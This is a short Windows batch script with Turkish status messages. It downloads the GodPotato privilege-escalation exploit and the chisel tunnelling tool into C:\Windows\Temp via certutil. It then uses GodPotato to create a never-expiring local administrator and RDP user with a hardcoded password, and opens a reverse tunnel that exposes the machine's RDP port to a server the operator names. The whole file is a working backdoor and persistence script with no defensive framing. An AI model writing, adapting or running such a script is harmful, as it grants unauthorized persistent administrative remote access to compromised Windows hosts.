:: client.bat
@echo off
setlocal EnableDelayedExpansion

:ask_ip
set /p "IP=Server IP: "
if "%IP%"=="" goto ask_ip

:ask_port
set /p "PORT=Port: "
if "%PORT%"=="" goto ask_port

set "USER=ashbackup"
set "PASS=P@ssw0rd!2026"
set "DIR=C:\Windows\Temp"

if not exist "%DIR%" mkdir "%DIR%"

if not exist "%DIR%\GodPotato-NET4.exe" (
    echo [*] GodPotato indiriliyor...
    certutil -urlcache -split -f "https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe" "%DIR%\GodPotato-NET4.exe"
)

if not exist "%DIR%\chisel.exe" (
    echo [*] chisel indiriliyor...
    certutil -urlcache -split -f "https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip" "%DIR%\chisel.zip"
    tar -xf "%DIR%\chisel.zip" -C "%DIR%"
    del "%DIR%\chisel.zip"
)

echo [*] kullanici olusturuluyor: %USER%
"%DIR%\GodPotato-NET4.exe" -cmd "cmd /c net user %USER% %PASS% /add /expires:never"
"%DIR%\GodPotato-NET4.exe" -cmd "cmd /c net localgroup administrators %USER% /add"
"%DIR%\GodPotato-NET4.exe" -cmd "cmd /c net localgroup ^"Remote Desktop Users^" %USER% /add"

echo [*] chisel client: %IP%:%PORT% (SYSTEM)
echo [*] RDP: kendi makinenden 127.0.0.1:13389
"%DIR%\GodPotato-NET4.exe" -cmd "cmd /c %DIR%\chisel.exe client %IP%:%PORT% R:13389:127.0.0.1:3389"
